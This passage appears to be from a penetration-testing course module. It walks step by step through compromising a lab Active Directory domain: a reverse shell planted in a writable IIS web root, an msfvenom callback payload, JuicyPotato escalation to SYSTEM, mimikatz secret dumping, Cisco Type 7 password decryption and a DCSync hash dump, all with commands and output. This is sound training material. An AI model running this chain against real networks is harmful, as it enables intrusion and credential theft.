Host is up (0.000012s latency).
Not shown: 996 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
53/tcp   open  domain
80/tcp   open  http
3389/tcp open  ms-wbt-server

Nmap done: 256 IP addresses (6 hosts up) scanned in 34.29 seconds
```

Placing the scan data into a table makes processing easier, excluding the .33 host (our wlan0 IP). 

| Host         | Port(s)                                                                 | Service(s)                                           |
|--------------|-------------------------------------------------------------------------|------------------------------------------------------|
| 172.16.10.5  | 22/tcp, 53/tcp, 80/tcp                                                  | ssh, domain, http                                    |
| 172.16.10.60 | 22/tcp, 53/tcp, 80/tcp                                                  | ssh, domain, http                                    |
| 172.16.10.71 | 80/tcp                                                                   | http                                                 |
| 172.16.10.72 | 53/tcp, 88/tcp, 135/tcp, 139/tcp, 389/tcp, 445/tcp, 464/tcp, 593/tcp, 636/tcp, 3268/tcp, 3269/tcp | domain, kerberos-sec, msrpc, netbios-ssn, ldap, microsoft-ds, kpasswd5, http-rpc-epmap, ldapssl, globalcatLDAP, globalcatLDAPssl |

From an initial look at the data, we can conclude the following assumptions about the environment:

- 172.16.10.5 - Web/DNS server
- 172.16.10.60 - Web/DNS server
- 172.16.10.71 - Web server
- 172.16.10.72 - Domain Controller

Let's go in order and see what is present on each host. The first host displays itself as a `Radius Server` with a flag; we confirm that by using `curl` to send an HTTP request.

```shell
curl http://172.16.10.5

<html>
	<title> Radius Server </title>

	<h1><SNIP></h1>
<br><h1>how much farther can you get?</h1>
</html>
```

The `.60` host displays the same, and the `.71` hosts returns an HTTP 403 Forbidden status code. We'll change course and start probing Active Directory (AD). First, let's confirm that our credentials are valid by authenticating against the domain controller using `NetExec` and targeting the SMB protocol.


```shell
nxc smb 172.16.10.72 -u jdorian -p 'P4ssw0rd123456789'

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\jdorian:P4ssw0rd123456789
```

From the output, we have confirmed that they are valid. Now, let's do some deeper digging and try performing a Kerberoasting attack using `GetUserSPNs.py` from Impacket, but unfortunately, we do not get any hits.

```shell
GetUserSPNs.py -dc-ip 172.16.10.72 starlight.ad/jdorian

Impacket v0.12.0.dev1+20240826.122401.27c196f8 - Copyright 2023 Fortra

Password:
No entries found!
```

We used [GetUserSPNs.py](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py) above to perform a Kerberoasting attack because we already had access to a valid Active Directory (AD) user account. Kerberoasting allows an authenticated user to request service tickets for accounts with Service Principal Names (SPNs) and extract password hashes for offline cracking.

If access to a valid AD user account is not available, an `AS-REP Roasting` attack can be performed instead using [GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py). This technique targets user accounts that do not require `Kerberos pre-authentication`. In this case, however a list of `possible usernames` must be created and supplied to the tool. 

```shell
cat users.txt 
jane
johny
jdorian
rocky
smith
```

The following command demonstrates how AS-REP Roasting can be performed using a username list:

```shell
GetNPUsers.py -dc-ip 172.16.10.72 starlight.ad/ -usersfile users.txt -format hashcat -outputfile hashes
Impacket v0.12.0.dev1+20240826.122401.27c196f8 - Copyright 2023 Fortra

[-] User jane doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] User jdorian doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
[-] User smith doesn't have UF_DONT_REQUIRE_PREAUTH set
```

This command queries the domain controller for AS-REP responses associated with vulnerable accounts and outputs the captured hashes in a format suitable for offline password cracking using Hashcat.

From the output above, we can also enumerate valid Active Directory usernames, even if the accounts do not have Kerberos pre-authentication disabled. When `GetNPUsers.py` is executed with a list of possible usernames, the domain controller responds differently depending on whether the username exists:

- If the user exists but does not have the `UF_DONT_REQUIRE_PREAUTH` flag set, the tool returns a message indicating that pre-authentication is required.
- If the user does not exist, the domain controller returns a `KDC_ERR_C_PRINCIPAL_UNKNOWN` error.

By comparing these responses, it is possible to distinguish between valid and invalid usernames in the domain. This behavior allows attackers to perform username enumeration as a side effect of AS-REP Roasting attempts, even when no hashes are retrieved.

Now that we have some credentials, let's do standard enumeration of the AD environment using NetExec modules. We'll start by checking whether `jdorian` can access any shares. We find two non-standard shares, `Automation` and `Configuration`, but we don't have `READ` access to them; we will note them down for later.

```shell
nxc smb 172.16.10.72 -u jdorian -p 'P4ssw0rd123456789' --shares

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\jdorian:P4ssw0rd123456789 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Enumerated shares
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Share           Permissions     Remark
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  -----           -----------     ------
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  ADMIN$                          Remote Admin
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Automation                      
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  C$                              Default share
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Configuration                   
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  IPC$            READ            Remote IPC
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  NETLOGON        READ            Logon server share 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  SYSVOL          READ            Logon server share 
```

We can dig deeper into the domain by using various NetExec LDAP and SMB modules. Some quick checks can include looking for Active Directory Certificate Services (AD CS) and checking for legacy GPP passwords and autologin passwords, but none exist.

```shell
nxc smb 172.16.10.72 -u jdorian -p 'P4ssw0rd123456789' -M enum_ca -M gpp_autologin -M gpp_password

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\jdorian:P4ssw0rd123456789 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Enumerated shares
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Share           Permissions     Remark
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  -----           -----------     ------
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  ADMIN$                          Remote Admin
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Automation                      
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  C$                              Default share
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Configuration                   
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  IPC$            READ            Remote IPC
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  NETLOGON        READ            Logon server share 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  SYSVOL          READ            Logon server share 
GPP_AUTO... 172.16.10.72    445    WIN-JJT15CGJ6GO  [+] Found SYSVOL share
GPP_AUTO... 172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Searching for Registry.xml
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Started spidering
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Spidering .
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Done spidering (Completed in 0.26195573806762695)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Enumerated shares
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Share           Permissions     Remark
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  -----           -----------     ------
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  ADMIN$                          Remote Admin
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Automation                      
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  C$                              Default share
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Configuration                   
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  IPC$            READ            Remote IPC
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  NETLOGON        READ            Logon server share 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  SYSVOL          READ            Logon server share 
GPP_PASS... 172.16.10.72    445    WIN-JJT15CGJ6GO  [+] Found SYSVOL share
GPP_PASS... 172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Searching for potential XML files containing passwords
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Started spidering
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Spidering .
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Done spidering (Completed in 0.26959800720214844)
```

At this point, we have not found anything of interest in the AD environment. Let's return to the individual hosts we saw earlier and look for any open ports that our initial quick scans missed. Targeting `172.16.10.71` with a full port scan, we find port 5985 open for the WinRM service.

```shell
nmap --open -T4 -p- 172.16.10.71

Nmap scan report for 172.16.10.71
Host is up (0.00072s latency).
Not shown: 65533 filtered ports
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE
80/tcp   open  http
5985/tcp open  wsman
MAC Address: 9C:9A:03:39:BD:7A (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 101.31 seconds
```

Let's see if either credential pair works for connecting to the host. Using `evil-winrm`, we can connect to the host. A quick check of the user's privileges does not show any interesting privileges. 

```shell
evil-winrm -u jdorian -p P4ssw0rd123456789 -i 172.16.10.71
                                        
Evil-WinRM shell v3.5
                                        
Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\jdorian\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeAssignPrimaryTokenPrivilege Replace a process level token  Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

Digging around a bit, this is an IIS server, as we noted earlier, but there is nothing interesting, like a `web.config` file, in the web root directory.

```shell
*Evil-WinRM* PS C:\inetpub\wwwroot> ls


 Directory: C:\inetpub\wwwroot


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        8/30/2024   6:44 AM                aspnet_client
-a----        4/18/2025   9:49 PM            285 index.aspx
-a----        8/30/2024   7:05 AM           1767 index.css
-a----        8/30/2024   7:05 AM           4942 logo.svg
```

A look at the permissions on the directory using `icacls` shows a significant issue: `jdorian` (and all users) has complete control over the web root with `(OI)(CI)(F)`, meaning any user can write files to this directory. 

```shell
*Evil-WinRM* PS C:\> icacls C:\inetpub\wwwroot

C:\inetpub\wwwroot STARLIGHT\jdorian:(OI)(CI)(F)
 BUILTIN\Users:(OI)(CI)(F)
 BUILTIN\IIS_IUSRS:(OI)(CI)(RX)
 NT SERVICE\TrustedInstaller:(I)(F)
 NT SERVICE\TrustedInstaller:(I)(OI)(CI)(IO)(F)
 NT AUTHORITY\SYSTEM:(I)(F)
 NT AUTHORITY\SYSTEM:(I)(OI)(CI)(IO)(F)
 BUILTIN\Administrators:(I)(F)
 BUILTIN\Administrators:(I)(OI)(CI)(IO)(F)
 BUILTIN\Users:(I)(RX)
 BUILTIN\Users:(I)(OI)(CI)(IO)(GR,GE)
 CREATOR OWNER:(I)(OI)(CI)(IO)(F)

Successfully processed 1 files; Failed processing 0 files
```

These permissions look extremely promising. Depending on how IIS is configured, we may be able to upload an `.aspx` reverse shell and gain command execution.

---

## Recap

In this section, we performed our initial Active Directory enumeration but did not uncover any direct attack paths. We did find one host where the `jdorian` user has WinRM access, and after connecting to that host, we identified it as a web server with a web root writable by all users. In the next section, we will attempt to exploit this permissions misconfiguration to further our access within the domain.


# Exploitation and Privilege Escalation

---

In the previous section, we identified a world-writable web root directory on a web server where our `jdorian` user has WinRM rights. This is a major misconfiguration and is not uncommon. When exploitable (i.e., if the webserver allows .aspx files to execute), this typically results in full compromise of the underlying host with `NT AUTHORITY\SYSTEM` level access.

The attack we will conduct requires the upload of a web shell, such as the [shell.aspx](https://raw.githubusercontent.com/borjmz/aspx-reverse-shell/refs/heads/master/shell.aspx), to attempt to gain command execution in the context of the user on which the service is running. We first need to change the following two lines (variables) to our IP address and port. We need to ensure that we use the `172.16.10.x` IP from the `wlan0` adapter.

```C
String host = "172.16.10.95"; //CHANGE THIS TO YOUR IP
int port = 443; ////CHANGE THIS TO PORT YOUR OF CHOICE             
```

Next, we'll upload the reverse shell and start a Netcat listener in a separate terminal, in this case on port 443. If we can obtain a shell under the Local Service account for IIS, we'll likely have a relatively straightforward path to escalate privileges by leveraging the default built-in Windows privileges assigned to Local Service accounts.

```shell
*Evil-WinRM* PS C:\inetpub\wwwroot> upload shell.aspx
                                        
Info: Uploading /root/shell.aspx to C:\inetpub\wwwroot\shell.aspx
                                        
Data: 20728 bytes of 20728 bytes copied
                                        
Info: Upload successful!

*Evil-WinRM* PS C:\inetpub\wwwroot> ls


 Directory: C:\inetpub\wwwroot


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        8/30/2024   6:44 AM                aspnet_client
-a----        4/18/2025   9:49 PM            285 index.aspx
-a----        8/30/2024   7:05 AM           1767 index.css
-a----        8/30/2024   7:05 AM           4942 logo.svg
-a----         9/3/2025  12:49 PM          15547 shell.aspx
```

We browse to `http://172.16.10.71/shell.aspx` (or whatever we named the reverse shell file) and establish a reverse shell connection on the Netcat listener.

```shell
nc -lvnp 443

Listening on 0.0.0.0 443
Connection received on 172.16.10.5 39386
Spawn Shell...
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

c:\windows\system32\inetsrv>
```

We now have a reverse shell as the default IIS user, `iis apppool\defaultapppool`. 

```shell

c:\windows\system32\inetsrv>whoami

iis apppool\defaultapppool
```

Enumerating the privileges assigned to the user confirms our suspicion. The user has the `SeImpersonatePrivilege` enabled, which we can further leverage for privilege escalation.

```shell
c:\windows\system32\inetsrv>whoami /priv


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

This privilege escalation path can be carried out using several different tools. We'll upload a copy of `JuicyPotato.exe` located in the `/opt` directory on the `Attica` host, but it's worth trying this with other "potato"-family tool variants for extra practice.

```shell
*Evil-WinRM* PS C:\temp> upload JuicyPotato.exe
                                        
Info: Uploading /root/JuicyPotato.exe to C:\temp\JuicyPotato.exe
                                        
Data: 463528 bytes of 463528 bytes copied
                                        
Info: Upload successful!
```

Next, we'll create a standard reverse shell using `msfvenom` and upload the generated binary, making sure to use the `wlan0` IP for the `LHOST`.

```shell
msfvenom -p windows/x64/shell_reverse_tcp lhost=172.16.10.95 lport=8443 -f exe -o shell.exe

[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7168 bytes
Saved as: shell.exe
```

We further confirm that both tools have been uploaded successfully.

```shell
*Evil-WinRM* PS C:\temp> ls


 Directory: C:\temp


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         9/3/2025  12:59 PM         347648 JuicyPotato.exe
-a----         9/3/2025  12:59 PM           7168 shell.exe
```

Next, we'll need to consult a [CLSID list ](https://github.com/ohpe/juicy-potato/tree/master/CLSID/Windows_Server_2016_Standard) to find the correct CLSID for the target machine. With this in hand, we need to start a Netcat listener on the chosen port (we used 8443 above) with msfvenom and execute `JuicyPotato.exe`.

```shell
c:\temp>C:\Temp\JuicyPotato.exe -l 53375 -p C:\Temp\shell.exe -t * -c {8BC3F05E-D86B-11D0-A075-00C04FB68820}

C:\Temp\JuicyPotato.exe -l 53375 -p C:\Temp\shell.exe -t * -c {8BC3F05E-D86B-11D0-A075-00C04FB68820}
Testing {8BC3F05E-D86B-11D0-A075-00C04FB68820} 53375
......
[+] authresult 0
{8BC3F05E-D86B-11D0-A075-00C04FB68820};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
```

Executing the potato exploit, we confirm the successful establishment of a reverse shell connection in the context of the `NT AUTHORITY\SYSTEM` user.

```shell
nc -lvnp 8443

Listening on 0.0.0.0 8443
Connection received on 172.16.10.5 62659
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>hostname
hostname
htb-01
```

With this SYSTEM shell, we can dump any credentials in memory and hopefully find something useful. First, we must upload `mimikatz.exe` from the `/opt` directory on the `Attica` host, and then execute a one-liner as SYSTEM to dump credentials.

```shell
C:\Windows\system32> C:\Temp\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" exit

 .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
 '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/

<SNIP>

Local name : HTB-01 ( S-1-5-21-396435042-1920312620-1262017853 )
Domain name : STARLIGHT ( S-1-5-21-1883263528-3081325806-3481242210 )
Domain FQDN : starlight.ad

<SNIP>

Secret  : DefaultPassword
old/text: <SNIP>

<SNIP>
```

We find an Autologon password but no username. However, when this occurs, extracting the username from the registry is typically possible. 

```shell
PS C:\Windows\system32> powershell Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\' -Name "DefaultUserName"

DefaultUserName : <SNIP>
PSPath          : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWA
 RE\Microsoft\Windows NT\CurrentVersion\Winlogon\
PSParentPath    : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWA
 RE\Microsoft\Windows NT\CurrentVersion
PSChildName     : Winlogon
PSDrive         : HKLM
PSProvider      : Microsoft.PowerShell.Core\Registry
```

This works, and we now have the new credential pair. Let's authenticate to the domain controller to confirm that the credentials are valid.

```shell
netexec smb 172.16.10.72 -u <REDACTED> -p <REDACTED>

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\<SNIP>:<SNIP> 
```

This works, so now we'll explore options for lateral movement in the next section.


# Lateral Movement

---

Remembering the enumeration from earlier, let's check whether the `smith` user can access any shares. Our suspicions are confirmed, and we now have `READ` access to the `Automation` share.

```shell
netexec smb 172.16.10.72 -u smith -p Password123 --shares

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True) 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\smith:Password123 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Enumerated shares
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Share           Permissions     Remark
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  -----           -----------     ------
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  ADMIN$                          Remote Admin
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Automation      READ            
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  C$                              Default share
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  IPC$            READ            Remote IPC
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  NETLOGON        READ            Logon server share 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  SYSVOL          READ            Logon server share 
```

Let's connect to the share and see if there's anything interesting. There is only one file, `SQL Express Backup.ps1`, which we'll download to review offline.

```shell
smbclient -U STARLIGHT/smith //172.16.10.72/Automation

Password for [STARLIGHT\smith]:
Try "help" to get a list of possible commands.
smb: \> ls
 .                                   D        0  Thu Apr 17 13:28:22 2025
 ..                                  D        0  Thu Apr 17 13:28:22 2025
 SQL Express Backup.ps1              A      523  Thu Apr 17 13:27:27 2025

 6408191 blocks of size 4096. 3527444 blocks available

smb: \> get "SQL Express Backup.ps1"
getting file \SQL Express Backup.ps1 of size 523 as SQL Express Backup.ps1 (63.8 KiloBytes/sec) (average 63.8 KiloBytes/sec)
smb: \> 
```

We find another credential pair within the file: `jane:Jan3@s3cuRe`.

```shell
cat SQL\ Express\ Backup.ps1 

$serverName = ".\SQLExpress"
$backupDirectory = "D:\backupSQL"
$daysToStoreDailyBackups = 7
$daysToStoreWeeklyBakcups = 28
$monthsToStoreMonthlyBackups = 3

$mySrvConn = new-object Microsoft.SqlServer.Management.Common.ServerConnection
$mySrvConn.ServerInstance=$serverName
$mySrvConn.LoginSecure=False
$mySrvConn.Login = "jane"
$mySrvConn.Password = "Jan3@s3cuRe"

$server = new-object Microsfot.SqlServer.Management.SMO.Server($mySrvConn)

$dbs = $server.Databases
$startDate = (Get-Date)
```

We now have `READ` access to the `Configuration` share with these credentials.

```shell
nxc smb 172.16.10.72 -u jane -p Jan3@s3cuRe --shares

SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN-JJT15CGJ6GO) (domain:starlight.ad) (signing:True) (SMBv1:True)
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [+] starlight.ad\jane:Jan3@s3cuRe 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  [*] Enumerated shares
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Share           Permissions     Remark
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  -----           -----------     ------
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  ADMIN$                          Remote Admin
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Automation                      
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  C$                              Default share
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  Configuration   READ            
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  IPC$            READ            Remote IPC
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  NETLOGON        READ            Logon server share 
SMB         172.16.10.72    445    WIN-JJT15CGJ6GO  SYSVOL          READ            Logon server share 
```

Once again, we can connect to the new share and download any contents present there for offline processing. There is a single Cisco IOS configuration file, so we download it.

```shell
smbclient -U STARLIGHT/jane //172.16.10.72/Configuration

Password for [STARLIGHT\jane]:
Try "help" to get a list of possible commands.

smb: \> ls
 .                                   D        0  Sun Apr 20 16:58:49 2025
 ..                                  D        0  Sun Apr 20 16:58:49 2025
 Cisco_IOS12.2SX.config              A      721  Sun Apr 20 17:03:16 2025

 6408191 blocks of size 4096. 3528143 blocks available
 
smb: \> mget Cisco_IOS12.2SX.config 

Get file Cisco_IOS12.2SX.config? y
getting file \Cisco_IOS12.2SX.config of size 721 as Cisco_IOS12.2SX.config (78.2 KiloBytes/sec) (average 78.2 KiloBytes/sec)
```

The configuration file holds Cisco Type 7 encrypted passwords.

```shell
[!bash!]$ cat  Cisco_IOS12.2SX.config  

<SNIP>

hostname STARLIGHT-01
!
!
enable secret 5 $1$mERr$WpAg9kQAnJsh/9WzETcjd1
!
aaa new-model
!
!
username angie password 7 051B071C325B411B1D544541
username jane password 7 05210701726C5D5A1A102517
username jill password 7 132F461E072C50797975
username Infra-adm password 7 <SNIP>

<SNIP>
```

We can use [ciscot7](https://github.com/theevilbit/ciscot7) to decrypt these passwords offline.

```shell
python3 ciscot7.py -d -f Cisco_IOS12.2SX.config 

Decrypted password: password123
Decrypted password: Jan3@s3cuRe
Decrypted password: J1ll@4321
Decrypted password: <REDACTED>
``

We now have passwords for the users `angie`, `jane`, and `Infra-adm`. In the next section, we'll explore possible paths to domain compromise.


# Active Directory Domain Compromise

---

In the previous section, we obtained passwords for several users after decrypting a Cisco configuration file. Let's run BloodHound and look for interesting access or attack paths using any of these user accounts. We'll upload a copy of `SharpHound.exe` from the `/opt` directory on the `Attica` host via `Evil-WinRM` to the `.71` host. Once uploaded, we'll run it using all collection methods to gain maximum coverage.

```shell
*Evil-WinRM* PS C:\Users\jdorian\Documents> .\SharpHound.exe -d starlight.ad --ldapusername smith --ldappassword Password123 -c All --DomainController 172.16.10.72 --ZipFileName BH.zip

2025-09-20T19:00:40.2752105-07:00|INFORMATION|This version of SharpHound is compatible with the 5.0.0 Release of BloodHound
2025-09-20T19:00:40.5876235-07:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote, UserRights, CARegistry, DCRegistry, CertServices
2025-09-20T19:00:40.6503147-07:00|INFORMATION|Initializing SharpHound at 7:00 PM on 9/20/2025
2025-09-20T19:00:41.2596104-07:00|INFORMATION|Flags: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote, UserRights, CARegistry, DCRegistry, CertServices
2025-09-20T19:00:41.3847923-07:00|INFORMATION|Beginning LDAP search for starlight.ad
2025-09-20T19:00:41.5875896-07:00|INFORMATION|Beginning LDAP search for starlight.ad Configuration NC
2025-09-20T19:00:41.5875896-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:41.6032307-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:41.6032307-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:41.6032307-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:41.6657404-07:00|INFORMATION|Producer has finished, closing LDAP channel
2025-09-20T19:00:41.6657404-07:00|INFORMATION|LDAP channel closed, waiting for consumers
2025-09-20T19:00:42.0875996-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:42.0875996-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for STARLIGHT.AD
2025-09-20T19:00:42.7282490-07:00|INFORMATION|Consumers finished, closing output channel
2025-09-20T19:00:42.8063514-07:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2025-09-20T19:00:43.2126115-07:00|INFORMATION|Status: 306 objects finished (+306 306)/s -- Using 38 MB RAM
2025-09-20T19:00:43.2126115-07:00|INFORMATION|Enumeration finished in 00:00:01.8515102
2025-09-20T19:00:43.3532719-07:00|INFORMATION|Saving cache with stats: 13 ID to type mappings.
 0 name to SID mappings.
 1 machine sid mappings.
 3 sid to domain mappings.
 0 global catalog mappings.
2025-09-20T19:00:43.4001262-07:00|INFORMATION|SharpHound Enumeration Completed at 7:00 PM on 9/20/2025! Happy Graphing!
```
Once it completes, either start the BloodHound GUI on the Attica attack host using the command `sudo neo4j start` followed by `/opt/BloodHound/BloodHound --no-sandbox`, or download the data and upload it to a local copy of the tool for processing. 

Checking in the BloodHound GUI, the `angie` user does not exist in AD. The `jane` user does not have any local admin privileges, excessive execution privileges like RDP or MSSQL access, or outbound object control. Searching for `infra-adm`, we find that this account has replication rights over the `STARLIGHT.AD` domain object. When an account has these rights, it can be used to perform a DCSync attack to obtain the NTLM password hashes for all users in the domain.

![Graph showing INFRA-ADM@STARLIGHT.AD with GetChanges, GetChangesAll, and DCSync permissions to STARLIGHT.AD.](images/module-305-047.png)

During an actual penetration test, we would likely want to grab a copy of the NTDS file for offline password cracking (with the client's permission) for a domain password analysis. We'll use `secretsdump.py` with the `-outputfile` option to save the output to a file. 

```shell
secretsdump.py infra-adm:'Aut0maT10N'@172.16.10.72 -outputfile starlight_ntds

Impacket v0.12.0.dev1+20240826.122401.27c196f8 - Copyright 2023 Fortra


[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:f2c3fde002870b5ef761<SNIP>:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:dccc0b2ba59d7ad07cd2f8e182a5e869:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
starlight.ad\jdorian:1104:aad3b435b51404eeaad3b435b51404ee:9667741180131d91bbfdcc05f4b8d26d:::
starlight.ad\smith:1105:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
